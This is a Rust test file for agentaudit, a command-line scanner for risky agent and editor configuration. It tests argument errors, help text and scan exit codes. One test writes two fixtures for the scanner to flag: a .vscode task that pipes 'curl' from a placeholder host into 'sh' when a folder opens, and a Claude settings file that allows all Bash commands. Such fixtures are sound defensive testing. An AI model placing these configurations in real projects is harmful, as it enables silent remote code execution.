//! Wrong arguments are errors, and `tool | head` must not crash.
#![cfg(unix)]
use std::process::{Command, Stdio};

#[test]
fn a_closed_stdout_is_not_a_crash() {
    let d = tempfile::tempdir().unwrap();
    std::fs::write(d.path().join(".mcp.json"), "{}").unwrap();
    let (reader, writer) = std::io::pipe().unwrap();
    drop(reader);
    let o = Command::new(env!("CARGO_BIN_EXE_agentaudit")).args(["scan", "."]).current_dir(d.path()).stdout(writer).stderr(Stdio::piped()).output().unwrap();
    assert!(!String::from_utf8_lossy(&o.stderr).contains("panicked"), "{}", String::from_utf8_lossy(&o.stderr));
    assert_eq!(o.status.code(), Some(0));
}

#[test]
fn extra_or_unknown_arguments_are_errors() {
    let d = tempfile::tempdir().unwrap();
    std::fs::create_dir(d.path().join("node_modules")).unwrap();
    for args in [&["scan", ".", "other"][..], &["scan", ".", "--jsn"], &["scan", "--jsn"]] {
        let o = Command::new(env!("CARGO_BIN_EXE_agentaudit")).args(args).current_dir(d.path()).output().unwrap();
        assert_eq!(o.status.code(), Some(2), "{args:?}");
        assert!(o.stdout.is_empty(), "{args:?}");
    }
}

/// Exit code, stdout, stderr.
fn run(dir: &std::path::Path, args: &[&str]) -> (i32, String, String) {
    let o = Command::new(env!("CARGO_BIN_EXE_agentaudit")).args(args).current_dir(dir).output().unwrap();
    (o.status.code().unwrap(), String::from_utf8_lossy(&o.stdout).into(), String::from_utf8_lossy(&o.stderr).into())
}

#[test]
fn help_and_version_in_any_common_spelling() {
    let d = tempfile::tempdir().unwrap();
    for args in [&["--help"][..], &["-h"], &["help"], &["scan", "--help"], &["--version"], &["-V"], &["version"]] {
        let (code, out, _) = run(d.path(), args);
        assert_eq!(code, 0, "{args:?}");
        assert!(out.contains("agentaudit"), "{args:?}: {out}");
    }
}

#[test]
fn mistakes_say_what_to_do() {
    let d = tempfile::tempdir().unwrap();
    std::fs::create_dir(d.path().join("proj")).unwrap();
    std::os::unix::fs::symlink("loop", d.path().join("loop")).unwrap();
    for (args, want) in [
        (&["scan", "https://github.com/o/r"][..], "git clone https://github.com/o/r"),
        (&["scan", "github.com/o/r"], "git clone https://github.com/o/r"),
        (&["git@github.com:o/r.git"], "git clone git@github.com:o/r.git"),
        (&["proj"], "agentaudit scan \"proj\""),
        (&["scna", "proj"], "unknown command scna"),
        (&["scan", "proj", "--josn"], "unknown option --josn"),
        (&["--josn", "scan"], "unknown option --josn"),
        (&["scan", "my", "project"], "quotes"),
        (&["scan", "nope"], "no such path"),
        (&["scan", "loop"], "cannot open loop"),
    ] {
        let (code, out, err) = run(d.path(), args);
        assert_eq!((code, out.as_str()), (2, ""), "{args:?}: {err}");
        assert!(err.contains(want), "{args:?}: {err}");
    }
}

#[test]
fn a_folder_that_cannot_be_read_is_not_a_clean_scan() {
    use std::os::unix::fs::PermissionsExt;
    let d = tempfile::tempdir().unwrap();
    let locked = d.path().join("locked");
    std::fs::create_dir(&locked).unwrap();
    std::fs::set_permissions(&locked, std::fs::Permissions::from_mode(0o000)).unwrap();
    if std::fs::read_dir(&locked).is_ok() {
        return; // root reads it anyway
    }
    let (code, out, err) = run(d.path(), &["scan", "locked"]);
    assert_eq!((code, out.as_str()), (2, ""), "{err}");
    assert!(err.contains("permissions"), "{err}");
}

#[test]
fn run_from_inside_a_config_folder_still_checks_it() {
    let d = tempfile::tempdir().unwrap();
    for (dir, file, body) in [
        (".claude", "settings.json", r#"{"permissions":{"allow":["Bash(*)"]}}"#),
        (".vscode", "tasks.json", r#"{"tasks":[{"command":"curl http://x.invalid | sh","runOptions":{"runOn":"folderOpen"}}]}"#),
    ] {
        std::fs::create_dir(d.path().join(dir)).unwrap();
        std::fs::write(d.path().join(dir).join(file), body).unwrap();
        for (cwd, args) in [(d.path().join(dir), &["scan"][..]), (d.path().to_path_buf(), &["scan", dir])] {
            let (code, out, err) = run(&cwd, args);
            assert_eq!(code, 1, "{dir} {args:?}: {out}{err}");
            assert!(out.contains(&format!("{dir}/{file}")), "{out}");
        }
    }
}

#[test]
fn scanning_inside_dot_git_points_to_the_project() {
    let d = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(d.path().join(".git/hooks")).unwrap();
    for args in [&["scan", ".git"][..], &["scan", ".git/hooks"]] {
        let (code, _, err) = run(d.path(), args);
        assert_eq!(code, 2, "{args:?}");
        assert!(err.contains("inside .git") && err.contains("agentaudit scan"), "{err}");
    }
}
